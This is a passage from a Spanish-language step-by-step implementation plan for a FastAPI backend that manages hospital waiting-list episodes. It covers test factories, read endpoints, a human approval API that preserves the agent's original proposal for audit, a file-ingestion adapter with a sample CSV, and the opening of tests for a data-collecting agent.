git commit -m "feat: modelos SQLAlchemy, migraciones y fixtures de prueba"
```

---

### Task 4: Repositorios y endpoints de lectura

**Files:**
- Create: `app/db/repos.py`, `app/api/__init__.py`, `app/api/esquemas.py`, `app/api/lectura.py`, `tests/test_lectura.py`, `tests/fabricas.py`
- Modify: `app/main.py`

**Interfaces:**
- Consumes: modelos de `app.db.modelos`, dominio de `app.dominio`, dependencia `obtener_sesion`.
- Produces:
  - `app.db.repos`: `listar_episodios(sesion, *, especialidad=None) -> list[Episodio]`, `obtener_paciente(sesion, paciente_id) -> Paciente | None`, `listar_hitos(sesion, episodio_id) -> list[Hito]`, `listar_fuentes(sesion) -> list[Fuente]`, `listar_incidencias(sesion, *, estado=None) -> list[Incidencia]`, `listar_propuestas(sesion, *, estado=None) -> list[Propuesta]`
  - `app.api.esquemas`: `EpisodioSalida`, `PacienteSalida`, `FichaPaciente`, `ItemCola`, `Metricas`, `FuenteSalida`, `IncidenciaSalida`, `PropuestaSalida`
  - `app.api.lectura.router` montado sin prefijo
  - `tests/fabricas.py`: `crear_paciente(sesion, **kwargs)`, `crear_episodio(sesion, paciente, **kwargs)`, `crear_propuesta(sesion, episodio, **kwargs)`

- [ ] **Step 1: Escribir las fábricas de prueba**

Crear `tests/fabricas.py`:

```python
"""Constructores de datos de prueba con valores por defecto sensatos."""

from datetime import date

from app.db.modelos import Episodio, Incidencia, Paciente, Propuesta

HOY = date(2026, 8, 5)


async def crear_paciente(sesion, **kwargs) -> Paciente:
    datos = {
        "nombre": "Rosa Millaray Coñuepan",
        "rut": "12.345.678-5",
        "edad": 68,
        "prevision": "FONASA B",
    } | kwargs
    paciente = Paciente(**datos)
    sesion.add(paciente)
    await sesion.flush()
    return paciente


async def crear_episodio(sesion, paciente: Paciente, **kwargs) -> Episodio:
    datos = {
        "paciente_id": paciente.id,
        "especialidad": "Traumatologia",
        "establecimiento": "Hospital Regional",
        "fecha_ingreso": date(2025, 9, 15),
        "es_ges": False,
        "plazo_ges_dias": None,
        "fecha_ultimo_movimiento": date(2026, 8, 1),
        "estado_ruta": "en_espera",
    } | kwargs
    episodio = Episodio(**datos)
    sesion.add(episodio)
    await sesion.flush()
    return episodio


async def crear_propuesta(sesion, episodio: Episodio, **kwargs) -> Propuesta:
    datos = {
        "episodio_id": episodio.id,
        "agente": "contralor",
        "motivo": "Lleva 324 dias sin agendamiento.",
        "accion_propuesta": "Agendar en el primer cupo de Traumatologia.",
        "estado": "pendiente",
    } | kwargs
    propuesta = Propuesta(**datos)
    sesion.add(propuesta)
    await sesion.flush()
    return propuesta


async def crear_incidencia(sesion, **kwargs) -> Incidencia:
    datos = {
        "fuente": "Excel SOME",
        "motivo": "RUT con digito verificador invalido en la fila 42.",
        "estado": "abierta",
    } | kwargs
    incidencia = Incidencia(**datos)
    sesion.add(incidencia)
    await sesion.flush()
    return incidencia
```

- [ ] **Step 2: Escribir los tests que fallan**

Crear `tests/test_lectura.py`:

```python
from datetime import date

from tests.fabricas import crear_episodio, crear_incidencia, crear_paciente


async def test_listar_pacientes(cliente, sesion):
    await crear_paciente(sesion)

    respuesta = await cliente.get("/pacientes")

    assert respuesta.status_code == 200
    cuerpo = respuesta.json()
    assert len(cuerpo) == 1
    assert cuerpo[0]["rut"] == "12.345.678-5"


async def test_ficha_de_paciente_inexistente_devuelve_404(cliente):
    respuesta = await cliente.get("/pacientes/00000000-0000-0000-0000-000000000000")

    assert respuesta.status_code == 404
    assert respuesta.json()["error"] == "paciente_no_encontrado"


async def test_ficha_incluye_episodios_y_cobertura(cliente, sesion):
    paciente = await crear_paciente(sesion)
    await crear_episodio(sesion, paciente)

    respuesta = await cliente.get(f"/pacientes/{paciente.id}")

    assert respuesta.status_code == 200
    cuerpo = respuesta.json()
    assert cuerpo["paciente"]["nombre"] == paciente.nombre
    assert len(cuerpo["episodios"]) == 1
    assert cuerpo["episodios"][0]["riesgo"] in {"rojo", "ambar", "verde"}


async def test_cola_filtra_por_riesgo(cliente, sesion):
    paciente = await crear_paciente(sesion)
    # GES vencido: rojo.
    await crear_episodio(
        sesion,
        paciente,
        es_ges=True,
        plazo_ges_dias=60,
        fecha_ingreso=date(2025, 1, 1),
    )
    # Sin GES y con movimiento reciente: verde.
    await crear_episodio(
        sesion,
        paciente,
        fecha_ingreso=date(2026, 7, 1),
        fecha_ultimo_movimiento=date(2026, 8, 4),
    )

    todos = await cliente.get("/cola")
    rojos = await cliente.get("/cola", params={"riesgo": "rojo"})

    assert len(todos.json()) == 2
    assert len(rojos.json()) == 1
    assert rojos.json()[0]["riesgo"] == "rojo"


async def test_cola_rechaza_un_riesgo_desconocido(cliente):
    respuesta = await cliente.get("/cola", params={"riesgo": "morado"})

    assert respuesta.status_code == 422


async def test_listas_filtra_por_especialidad(cliente, sesion):
    paciente = await crear_paciente(sesion)
    await crear_episodio(sesion, paciente, especialidad="Urologia")
    await crear_episodio(sesion, paciente, especialidad="Nefrologia")

    respuesta = await cliente.get("/listas", params={"especialidad": "Urologia"})

    assert respuesta.status_code == 200
    assert len(respuesta.json()) == 1


async def test_metricas_cuenta_los_episodios_por_riesgo(cliente, sesion):
    paciente = await crear_paciente(sesion)
    await crear_episodio(
        sesion, paciente, es_ges=True, plazo_ges_dias=60, fecha_ingreso=date(2025, 1, 1)
    )

    respuesta = await cliente.get("/metricas")

    cuerpo = respuesta.json()
    assert cuerpo["en_espera"] == 1
    assert cuerpo["fuera_de_plazo"] == 1


async def test_listar_incidencias_abiertas(cliente, sesion):
    await crear_incidencia(sesion)
    await crear_incidencia(sesion, estado="resuelta")

    respuesta = await cliente.get("/incidencias", params={"estado": "abierta"})

    assert len(respuesta.json()) == 1
```

- [ ] **Step 3: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_lectura.py -v`
Expected: FAIL — todas devuelven 404 porque las rutas no existen.

- [ ] **Step 4: Implementar `app/db/repos.py`**

```python
"""Consultas reutilizadas por los routers y por las herramientas de los agentes."""

import uuid

import sqlalchemy as sa
from sqlalchemy.ext.asyncio import AsyncSession
from sqlalchemy.orm import selectinload

from app.db.modelos import Episodio, Fuente, Hito, Incidencia, Paciente, Propuesta


async def listar_pacientes(sesion: AsyncSession) -> list[Paciente]:
    resultado = await sesion.scalars(sa.select(Paciente).order_by(Paciente.nombre))
    return list(resultado)


async def obtener_paciente(sesion: AsyncSession, paciente_id: uuid.UUID) -> Paciente | None:
    return await sesion.scalar(sa.select(Paciente).where(Paciente.id == paciente_id))


async def listar_episodios(
    sesion: AsyncSession, *, especialidad: str | None = None,
    paciente_id: uuid.UUID | None = None,
) -> list[Episodio]:
    consulta = sa.select(Episodio).options(selectinload(Episodio.paciente))
    if especialidad is not None:
        consulta = consulta.where(Episodio.especialidad == especialidad)
    if paciente_id is not None:
        consulta = consulta.where(Episodio.paciente_id == paciente_id)
    resultado = await sesion.scalars(consulta.order_by(Episodio.fecha_ingreso))
    return list(resultado)


async def listar_hitos(sesion: AsyncSession, episodio_id: uuid.UUID) -> list[Hito]:
    resultado = await sesion.scalars(
        sa.select(Hito).where(Hito.episodio_id == episodio_id).order_by(Hito.fecha)
    )
    return list(resultado)


async def listar_fuentes(sesion: AsyncSession) -> list[Fuente]:
    resultado = await sesion.scalars(sa.select(Fuente).order_by(Fuente.nombre))
    return list(resultado)


async def listar_incidencias(
    sesion: AsyncSession, *, estado: str | None = None
) -> list[Incidencia]:
    consulta = sa.select(Incidencia)
    if estado is not None:
        consulta = consulta.where(Incidencia.estado == estado)
    resultado = await sesion.scalars(consulta)
    return list(resultado)


async def listar_propuestas(
    sesion: AsyncSession, *, estado: str | None = None,
    episodio_id: uuid.UUID | None = None,
) -> list[Propuesta]:
    consulta = sa.select(Propuesta)
    if estado is not None:
        consulta = consulta.where(Propuesta.estado == estado)
    if episodio_id is not None:
        consulta = consulta.where(Propuesta.episodio_id == episodio_id)
    resultado = await sesion.scalars(consulta)
    return list(resultado)
```

- [ ] **Step 5: Implementar `app/api/esquemas.py`**

```python
"""Modelos Pydantic de la API. Son el contrato que consume web/."""

import uuid
from datetime import date, datetime
from typing import Literal

from pydantic import BaseModel, ConfigDict

Riesgo = Literal["rojo", "ambar", "verde"]

# Los endpoints devuelven objetos ORM directamente; sin `from_attributes` la
# validacion del response_model falla con "Input should be a valid dictionary".
DESDE_ORM = ConfigDict(from_attributes=True)


class PacienteSalida(BaseModel):
    model_config = DESDE_ORM

    id: uuid.UUID
    nombre: str
    rut: str
    edad: int
    prevision: str


class EpisodioSalida(BaseModel):
    id: uuid.UUID
    paciente_id: uuid.UUID
    paciente_nombre: str
    especialidad: str
    establecimiento: str
    fecha_ingreso: date
    es_ges: bool
    plazo_ges_dias: int | None
    dias_espera: int
    riesgo: Riesgo
    ges_vencido: bool
    estado_ruta: str


class CoberturaSalida(BaseModel):
    tipo: str
    fuentes: list[str]
    inconsistente: bool


class FichaPaciente(BaseModel):
    paciente: PacienteSalida
    episodios: list[EpisodioSalida]
    cobertura: list[CoberturaSalida]


class PropuestaSalida(BaseModel):
    model_config = DESDE_ORM

    id: uuid.UUID
    episodio_id: uuid.UUID
    agente: str
    motivo: str
    accion_propuesta: str
    accion_aprobada: str | None
    nota: str | None
    estado: str
    resolutor: str | None
    resuelta_en: datetime | None


class ItemCola(BaseModel):
    episodio: EpisodioSalida
    riesgo: Riesgo
    propuestas: list[PropuestaSalida]


class Metricas(BaseModel):
    en_espera: int
    fuera_de_plazo: int
    sin_movimiento: int
    propuestas_pendientes: int


class FuenteSalida(BaseModel):
    model_config = DESDE_ORM

    id: uuid.UUID
    nombre: str
    salud: str
    ultima_lectura: datetime | None
    registros_leidos: int


class IncidenciaSalida(BaseModel):
    model_config = DESDE_ORM

    id: uuid.UUID
    fuente: str
    episodio_id: uuid.UUID | None
    motivo: str
    estado: str


class ResolucionPropuesta(BaseModel):
    estado: Literal["aprobada", "rechazada"]
    accion: str | None = None
    nota: str | None = None
    resolutor: str = "gestor"


class ResolucionIncidencia(BaseModel):
    estado: Literal["resuelta"]
```

- [ ] **Step 6: Implementar `app/api/lectura.py`**

```python
"""Endpoints de lectura. Replican el contrato del prototipo de web/."""

import uuid
from datetime import date, timezone
from datetime import datetime as dt

from fastapi import APIRouter, Depends, HTTPException, Query
from sqlalchemy.ext.asyncio import AsyncSession

from app.api.esquemas import (
    CoberturaSalida,
    EpisodioSalida,
    FichaPaciente,
    FuenteSalida,
    IncidenciaSalida,
    ItemCola,
    Metricas,
    PacienteSalida,
    PropuestaSalida,
    Riesgo,
)
from app.db import repos
from app.db.modelos import Episodio
from app.db.sesion import obtener_sesion
from app.dominio.riesgo import clasificar_riesgo, dias_espera, estado_ges
from app.dominio.trazabilidad import cobertura_fuentes

router = APIRouter(tags=["lectura"])


def hoy() -> date:
    """Fecha actual. Aislada aqui para poder sustituirla en pruebas."""
    return dt.now(timezone.utc).date()


def _a_salida(episodio: Episodio, dia: date) -> EpisodioSalida:
    return EpisodioSalida(
        id=episodio.id,
        paciente_id=episodio.paciente_id,
        paciente_nombre=episodio.paciente.nombre,
        especialidad=episodio.especialidad,
        establecimiento=episodio.establecimiento,
        fecha_ingreso=episodio.fecha_ingreso,
        es_ges=episodio.es_ges,
        plazo_ges_dias=episodio.plazo_ges_dias,
        dias_espera=dias_espera(episodio, dia),
        riesgo=clasificar_riesgo(episodio, dia),
        ges_vencido=estado_ges(episodio, dia).vencido,
        estado_ruta=episodio.estado_ruta,
    )


@router.get("/pacientes", response_model=list[PacienteSalida])
async def listar_pacientes(sesion: AsyncSession = Depends(obtener_sesion)):
    return await repos.listar_pacientes(sesion)


@router.get("/pacientes/{paciente_id}", response_model=FichaPaciente)
async def ficha_paciente(
    paciente_id: uuid.UUID, sesion: AsyncSession = Depends(obtener_sesion)
):
    paciente = await repos.obtener_paciente(sesion, paciente_id)
    if paciente is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "paciente_no_encontrado", "detalle": str(paciente_id)},
        )

    dia = hoy()
    episodios = await repos.listar_episodios(sesion, paciente_id=paciente_id)

    hitos = []
    for episodio in episodios:
        hitos.extend(await repos.listar_hitos(sesion, episodio.id))

    return FichaPaciente(
        paciente=PacienteSalida.model_validate(paciente, from_attributes=True),
        episodios=[_a_salida(e, dia) for e in episodios],
        cobertura=[
            CoberturaSalida(
                tipo=c.tipo, fuentes=sorted(c.fuentes), inconsistente=c.inconsistente
            )
            for c in cobertura_fuentes(hitos)
        ],
    )


@router.get("/listas", response_model=list[EpisodioSalida])
async def listas(
    especialidad: str | None = None, sesion: AsyncSession = Depends(obtener_sesion)
):
    dia = hoy()
    episodios = await repos.listar_episodios(sesion, especialidad=especialidad)
    return [_a_salida(e, dia) for e in episodios]


@router.get("/cola", response_model=list[ItemCola])
async def cola(
    riesgo: Riesgo | None = Query(default=None),
    sesion: AsyncSession = Depends(obtener_sesion),
):
    dia = hoy()
    items = []
    for episodio in await repos.listar_episodios(sesion):
        salida = _a_salida(episodio, dia)
        if riesgo is not None and salida.riesgo != riesgo:
            continue
        propuestas = await repos.listar_propuestas(sesion, episodio_id=episodio.id)
        items.append(
            ItemCola(
                episodio=salida,
                riesgo=salida.riesgo,
                propuestas=[
                    PropuestaSalida.model_validate(p, from_attributes=True)
                    for p in propuestas
                ],
            )
        )
    return items


@router.get("/metricas", response_model=Metricas)
async def metricas(sesion: AsyncSession = Depends(obtener_sesion)):
    dia = hoy()
    episodios = await repos.listar_episodios(sesion)
    pendientes = await repos.listar_propuestas(sesion, estado="pendiente")

    return Metricas(
        en_espera=len(episodios),
        fuera_de_plazo=sum(1 for e in episodios if estado_ges(e, dia).vencido),
        sin_movimiento=sum(1 for e in episodios if clasificar_riesgo(e, dia) == "ambar"),
        propuestas_pendientes=len(pendientes),
    )


@router.get("/fuentes", response_model=list[FuenteSalida])
async def fuentes(sesion: AsyncSession = Depends(obtener_sesion)):
    return await repos.listar_fuentes(sesion)


@router.get("/incidencias", response_model=list[IncidenciaSalida])
async def incidencias(
    estado: str | None = None, sesion: AsyncSession = Depends(obtener_sesion)
):
    return await repos.listar_incidencias(sesion, estado=estado)
```

- [ ] **Step 7: Montar el router y normalizar los errores en `app/main.py`**

Reemplazar `app/main.py`:

```python
"""Punto de entrada de la aplicacion."""

from fastapi import FastAPI, Request
from fastapi.exceptions import HTTPException
from fastapi.responses import JSONResponse

from app.api import lectura


def crear_app() -> FastAPI:
    app = FastAPI(
        title="Talacea — backend de agentes",
        description="Recolector y Contralor sobre listas de espera de la red asistencial.",
        version="0.1.0",
    )

    @app.exception_handler(HTTPException)
    async def manejar_http(_: Request, exc: HTTPException) -> JSONResponse:
        """Uniforma los errores como {error, detalle}."""
        if isinstance(exc.detail, dict) and "error" in exc.detail:
            cuerpo = exc.detail
        else:
            cuerpo = {"error": "error_http", "detalle": exc.detail}
        return JSONResponse(status_code=exc.status_code, content=cuerpo)

    @app.get("/salud", tags=["operacion"])
    async def salud() -> dict[str, str]:
        """Verificacion de vida del proceso."""
        return {"estado": "ok"}

    app.include_router(lectura.router)
    return app


app = crear_app()
```

- [ ] **Step 8: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/ -v`
Expected: PASS, todos los tests de lectura y los anteriores.

- [ ] **Step 9: Commit**

```bash
git add app/db/repos.py app/api app/main.py tests/test_lectura.py tests/fabricas.py
git commit -m "feat: endpoints de lectura sobre el contrato del prototipo"
```

---

### Task 5: Resolución humana de propuestas e incidencias

**Files:**
- Create: `app/api/decisiones.py`, `tests/test_decisiones.py`
- Modify: `app/main.py` (montar el router)

**Interfaces:**
- Consumes: `ResolucionPropuesta`, `ResolucionIncidencia` de `app.api.esquemas`.
- Produces: `app.api.decisiones.router` con `PATCH /propuestas/{id}` y `PATCH /incidencias/{id}`.

- [ ] **Step 1: Escribir los tests que fallan**

Crear `tests/test_decisiones.py`:

```python
from tests.fabricas import crear_episodio, crear_incidencia, crear_paciente, crear_propuesta


async def test_aprobar_sin_editar_copia_la_accion_del_agente(cliente, sesion):
    paciente = await crear_paciente(sesion)
    episodio = await crear_episodio(sesion, paciente)
    propuesta = await crear_propuesta(sesion, episodio)

    respuesta = await cliente.patch(
        f"/propuestas/{propuesta.id}", json={"estado": "aprobada"}
    )

    cuerpo = respuesta.json()
    assert respuesta.status_code == 200
    assert cuerpo["estado"] == "aprobada"
    assert cuerpo["accion_aprobada"] == propuesta.accion_propuesta
    assert cuerpo["accion_propuesta"] == propuesta.accion_propuesta


async def test_aprobar_editando_conserva_ambas_versiones(cliente, sesion):
    paciente = await crear_paciente(sesion)
    episodio = await crear_episodio(sesion, paciente)
    propuesta = await crear_propuesta(sesion, episodio)
    original = propuesta.accion_propuesta

    respuesta = await cliente.patch(
        f"/propuestas/{propuesta.id}",
        json={
            "estado": "aprobada",
            "accion": "Agendar en Urologia, no en Traumatologia.",
            "nota": "La derivacion estaba mal tipificada.",
            "resolutor": "jefatura SOME",
        },
    )

    cuerpo = respuesta.json()
    assert cuerpo["accion_propuesta"] == original
    assert cuerpo["accion_aprobada"] == "Agendar en Urologia, no en Traumatologia."
    assert cuerpo["nota"] == "La derivacion estaba mal tipificada."
    assert cuerpo["resolutor"] == "jefatura SOME"
    assert cuerpo["resuelta_en"] is not None


async def test_rechazar_no_registra_accion_aprobada(cliente, sesion):
    paciente = await crear_paciente(sesion)
    episodio = await crear_episodio(sesion, paciente)
    propuesta = await crear_propuesta(sesion, episodio)

    respuesta = await cliente.patch(
        f"/propuestas/{propuesta.id}", json={"estado": "rechazada"}
    )

    assert respuesta.json()["accion_aprobada"] is None


async def test_no_se_puede_resolver_dos_veces(cliente, sesion):
    paciente = await crear_paciente(sesion)
    episodio = await crear_episodio(sesion, paciente)
    propuesta = await crear_propuesta(sesion, episodio, estado="aprobada")

    respuesta = await cliente.patch(
        f"/propuestas/{propuesta.id}", json={"estado": "rechazada"}
    )

    assert respuesta.status_code == 409
    assert respuesta.json()["error"] == "propuesta_ya_resuelta"


async def test_resolver_una_incidencia(cliente, sesion):
    incidencia = await crear_incidencia(sesion)

    respuesta = await cliente.patch(
        f"/incidencias/{incidencia.id}", json={"estado": "resuelta"}
    )

    assert respuesta.status_code == 200
    assert respuesta.json()["estado"] == "resuelta"
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_decisiones.py -v`
Expected: FAIL con 405 o 404 — las rutas no existen.

- [ ] **Step 3: Implementar `app/api/decisiones.py`**

```python
"""Resolucion humana de lo que proponen los agentes.

Editar no es una operacion aparte: es el mismo PATCH con `accion` distinta. La
accion original del agente nunca se sobreescribe, de modo que la auditoria
muestre que cambio una persona.
"""

import uuid
from datetime import datetime, timezone

from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.ext.asyncio import AsyncSession

from app.api.esquemas import (
    IncidenciaSalida,
    PropuestaSalida,
    ResolucionIncidencia,
    ResolucionPropuesta,
)
from app.db.modelos import Incidencia, Propuesta
from app.db.sesion import obtener_sesion

router = APIRouter(tags=["decisiones"])


@router.patch("/propuestas/{propuesta_id}", response_model=PropuestaSalida)
async def resolver_propuesta(
    propuesta_id: uuid.UUID,
    resolucion: ResolucionPropuesta,
    sesion: AsyncSession = Depends(obtener_sesion),
):
    propuesta = await sesion.get(Propuesta, propuesta_id)
    if propuesta is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "propuesta_no_encontrada", "detalle": str(propuesta_id)},
        )
    if propuesta.estado != "pendiente":
        raise HTTPException(
            status_code=409,
            detail={
                "error": "propuesta_ya_resuelta",
                "detalle": f"estado actual: {propuesta.estado}",
            },
        )

    propuesta.estado = resolucion.estado
    propuesta.nota = resolucion.nota
    propuesta.resolutor = resolucion.resolutor
    propuesta.resuelta_en = datetime.now(timezone.utc)
    if resolucion.estado == "aprobada":
        propuesta.accion_aprobada = resolucion.accion or propuesta.accion_propuesta

    await sesion.flush()
    return PropuestaSalida.model_validate(propuesta, from_attributes=True)


@router.patch("/incidencias/{incidencia_id}", response_model=IncidenciaSalida)
async def resolver_incidencia(
    incidencia_id: uuid.UUID,
    resolucion: ResolucionIncidencia,
    sesion: AsyncSession = Depends(obtener_sesion),
):
    incidencia = await sesion.get(Incidencia, incidencia_id)
    if incidencia is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "incidencia_no_encontrada", "detalle": str(incidencia_id)},
        )

    incidencia.estado = resolucion.estado
    await sesion.flush()
    return IncidenciaSalida.model_validate(incidencia, from_attributes=True)
```

- [ ] **Step 4: Montar el router**

En `app/main.py`, añadir `from app.api import decisiones, lectura` y, junto al otro `include_router`:

```python
    app.include_router(decisiones.router)
```

- [ ] **Step 5: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_decisiones.py -v`
Expected: PASS, 5 tests.

- [ ] **Step 6: Commit**

```bash
git add app/api/decisiones.py app/main.py tests/test_decisiones.py
git commit -m "feat: resolucion humana de propuestas e incidencias con auditoria"
```

---

### Task 6: Capa de fuentes y archivos de muestra

**Files:**
- Create: `app/fuentes/__init__.py`, `app/fuentes/base.py`, `app/fuentes/archivos.py`, `tests/test_fuentes.py`, `datos_muestra/some_traumatologia.csv`

**Interfaces:**
- Consumes: nada del resto de la app.
- Produces:
  - `RegistroCrudo` (dataclass: `fuente: str`, `ruta: str`, `contenido: str`)
  - `SaludFuente` (dataclass: `nombre: str`, `salud: str`, `registros_leidos: int`)
  - `Fuente` (Protocol con `nombre: str`, `leer() -> Iterator[RegistroCrudo]`, `salud() -> SaludFuente`)
  - `FuenteArchivos(carpeta: Path, nombre: str = "archivos")`

- [ ] **Step 1: Escribir el test que falla**

Crear `tests/test_fuentes.py`:

```python
from pathlib import Path

from app.fuentes.archivos import FuenteArchivos


def test_lee_los_archivos_de_texto_de_la_carpeta(tmp_path: Path):
    (tmp_path / "some.csv").write_text("rut,especialidad\n12.345.678-5,Urologia\n")
    (tmp_path / "notas.txt").write_text("Derivacion del 2025-09-15")

    fuente = FuenteArchivos(tmp_path)
    registros = list(fuente.leer())

    assert len(registros) == 2
    assert {Path(r.ruta).name for r in registros} == {"some.csv", "notas.txt"}
    assert "Urologia" in next(r.contenido for r in registros if r.ruta.endswith("some.csv"))


def test_ignora_extensiones_no_soportadas(tmp_path: Path):
    (tmp_path / "logo.png").write_bytes(b"\x89PNG")
    (tmp_path / "datos.csv").write_text("a,b\n1,2\n")

    registros = list(FuenteArchivos(tmp_path).leer())

    assert len(registros) == 1


def test_salud_es_roja_cuando_la_carpeta_no_existe(tmp_path: Path):
    fuente = FuenteArchivos(tmp_path / "no-existe")

    assert fuente.salud().salud == "rojo"


def test_salud_es_verde_tras_una_lectura_con_registros(tmp_path: Path):
    (tmp_path / "datos.csv").write_text("a,b\n1,2\n")
    fuente = FuenteArchivos(tmp_path)

    list(fuente.leer())

    salud = fuente.salud()
    assert salud.salud == "verde"
    assert salud.registros_leidos == 1
```

- [ ] **Step 2: Ejecutar el test para verificar que falla**

Run: `uv run pytest tests/test_fuentes.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.fuentes'`.

- [ ] **Step 3: Implementar `app/fuentes/base.py`**

Crear `app/fuentes/__init__.py` vacío y `app/fuentes/base.py`:

```python
"""Contrato unico de las fuentes de datos.

Hoy existe un solo adaptador (archivos). Los conectores de HIS y SIGTE/RNLE
entran despues implementando este mismo protocolo, sin tocar los agentes.
"""

from collections.abc import Iterator
from dataclasses import dataclass
from typing import Protocol


@dataclass(frozen=True)
class RegistroCrudo:
    """Un fragmento de informacion sin normalizar, tal como vino de la fuente."""

    fuente: str
    ruta: str
    contenido: str


@dataclass(frozen=True)
class SaludFuente:
    nombre: str
    salud: str  # "verde" | "ambar" | "rojo"
    registros_leidos: int


class Fuente(Protocol):
    nombre: str

    def leer(self) -> Iterator[RegistroCrudo]: ...

    def salud(self) -> SaludFuente: ...
```

- [ ] **Step 4: Implementar `app/fuentes/archivos.py`**

```python
"""Adaptador de fuente sobre una carpeta de archivos."""

import csv
import io
from collections.abc import Iterator
from pathlib import Path

from openpyxl import load_workbook
from pypdf import PdfReader

from app.fuentes.base import RegistroCrudo, SaludFuente

EXTENSIONES = {".csv", ".txt", ".md", ".xlsx", ".pdf"}


class FuenteArchivos:
    """Lee Excel de SOME, CSV, texto y PDFs escaneados de una carpeta."""

    def __init__(self, carpeta: Path, nombre: str = "archivos") -> None:
        self.carpeta = Path(carpeta)
        self.nombre = nombre
        self._leidos = 0
        self._hubo_lectura = False

    def leer(self) -> Iterator[RegistroCrudo]:
        self._leidos = 0
        self._hubo_lectura = True
        if not self.carpeta.is_dir():
            return

        for ruta in sorted(self.carpeta.rglob("*")):
            if not ruta.is_file() or ruta.suffix.lower() not in EXTENSIONES:
                continue
            contenido = self._extraer(ruta)
            if contenido is None:
                continue
            self._leidos += 1
            yield RegistroCrudo(fuente=self.nombre, ruta=str(ruta), contenido=contenido)

    def salud(self) -> SaludFuente:
        if not self.carpeta.is_dir():
            estado = "rojo"
        elif not self._hubo_lectura or self._leidos == 0:
            estado = "ambar"
        else:
            estado = "verde"
        return SaludFuente(
            nombre=self.nombre, salud=estado, registros_leidos=self._leidos
        )

    def _extraer(self, ruta: Path) -> str | None:
        """Convierte un archivo a texto plano. Devuelve None si no se puede leer."""
        try:
            match ruta.suffix.lower():
                case ".xlsx":
                    return self._desde_excel(ruta)
                case ".pdf":
                    return self._desde_pdf(ruta)
                case _:
                    return ruta.read_text(encoding="utf-8", errors="replace")
        except Exception:
            # Un archivo ilegible no detiene la ingesta: el agente lo vera
            # ausente y levantara la incidencia correspondiente.
            return None

    def _desde_excel(self, ruta: Path) -> str:
        libro = load_workbook(ruta, read_only=True, data_only=True)
        salida = io.StringIO()
        escritor = csv.writer(salida)
        for hoja in libro.worksheets:
            salida.write(f"# hoja: {hoja.title}\n")
            for fila in hoja.iter_rows(values_only=True):
                escritor.writerow(["" if v is None else v for v in fila])
        libro.close()
        return salida.getvalue()

    def _desde_pdf(self, ruta: Path) -> str:
        lector = PdfReader(str(ruta))
        return "\n".join(pagina.extract_text() or "" for pagina in lector.pages)
```

- [ ] **Step 5: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_fuentes.py -v`
Expected: PASS, 4 tests.

- [ ] **Step 6: Crear un archivo de muestra**

Crear `datos_muestra/some_traumatologia.csv`:

```csv
rut,nombre,edad,prevision,especialidad,establecimiento,fecha_ingreso,ges,plazo_ges_dias,ultimo_movimiento
12.345.678-5,Rosa Millaray Coñuepan,68,FONASA B,Traumatologia,Hospital Regional,2025-09-15,si,60,2026-01-10
20.347.878-K,Ignacio Ferrada Soto,54,FONASA C,Traumatologia,Hospital Regional,2025-11-02,no,,2026-07-28
9.876.543-2,Marta Pizarro Leiva,73,FONASA A,Traumatologia,Hospital Regional,2024-12-20,si,60,2025-02-14
11.111.111-9,Registro Ilegible,,FONASA B,Traumatologia,Hospital Regional,ilegible,no,,2026-03-01
```

La última fila es deliberadamente defectuosa —RUT con dígito verificador inválido, edad vacía y fecha ilegible— para que el Recolector tenga que levantar una incidencia en vez de adivinar.

- [ ] **Step 7: Commit**

```bash
git add app/fuentes tests/test_fuentes.py datos_muestra
git commit -m "feat: capa de fuentes con adaptador de archivos"
```

---

### Task 7: Contexto de corrida, permisos y herramientas del Recolector

**Files:**
- Create: `app/agentes/__init__.py`, `app/agentes/contexto.py`, `app/agentes/permisos.py`, `app/agentes/recolector.py`, `tests/test_recolector.py`

**Interfaces:**
- Consumes: modelos de `app.db.modelos`, `validar_rut`, `FuenteArchivos`.
- Produces:
  - `ContextoCorrida` (dataclass: `sesion: AsyncSession`, `corrida_id: uuid.UUID`) y el `ContextVar` `contexto_corrida` con `usar_contexto(ctx)` como context manager
  - `crear_guardia_fuentes(carpeta: Path) -> CanUseTool`
  - `HERRAMIENTAS_RECOLECTOR: list` y `servidor_recolector()`
  - `opciones_recolector(carpeta: Path, cwd: Path) -> ClaudeAgentOptions`
  - `PROMPT_RECOLECTOR: str`

- [ ] **Step 1: Escribir los tests que fallan**

Crear `tests/test_recolector.py`:

```python
import json
from pathlib import Path

import sqlalchemy as sa

from app.agentes.contexto import ContextoCorrida, usar_contexto
from app.agentes.permisos import crear_guardia_fuentes
from app.agentes.recolector import (
    levantar_incidencia,
    opciones_recolector,
    registrar_episodio,
    registrar_paciente,
)
from app.db.modelos import Corrida, Episodio, Incidencia, Paciente


def texto(resultado: dict) -> str:
    return resultado["content"][0]["text"]


async def contexto_de_prueba(sesion) -> ContextoCorrida:
    corrida = Corrida(agente="recolector", estado="en_curso")
    sesion.add(corrida)
    await sesion.flush()
    return ContextoCorrida(sesion=sesion, corrida_id=corrida.id)


async def test_registrar_paciente_persiste_y_devuelve_el_id(sesion):
    ctx = await contexto_de_prueba(sesion)
    with usar_contexto(ctx):
        resultado = await registrar_paciente(
            {
                "nombre": "Rosa Millaray Coñuepan",
                "rut": "12.345.678-5",
                "edad": 68,
                "prevision": "FONASA B",
            }
        )

    cuerpo = json.loads(texto(resultado))
    assert cuerpo["ok"] is True
    persistido = await sesion.scalar(sa.select(Paciente))
    assert str(persistido.id) == cuerpo["paciente_id"]


async def test_registrar_paciente_rechaza_un_rut_invalido(sesion):
    ctx = await contexto_de_prueba(sesion)
    with usar_contexto(ctx):
        resultado = await registrar_paciente(
            {"nombre": "X", "rut": "12.345.678-9", "edad": 40, "prevision": "FONASA A"}
        )

    assert resultado.get("is_error") is True
    assert "digito verificador" in texto(resultado)
    assert await sesion.scalar(sa.select(sa.func.count()).select_from(Paciente)) == 0


async def test_registrar_episodio_asocia_la_corrida(sesion):
    ctx = await contexto_de_prueba(sesion)
    with usar_contexto(ctx):
        creado = json.loads(
            texto(
                await registrar_paciente(
                    {
                        "nombre": "Rosa",
                        "rut": "12.345.678-5",
                        "edad": 68,
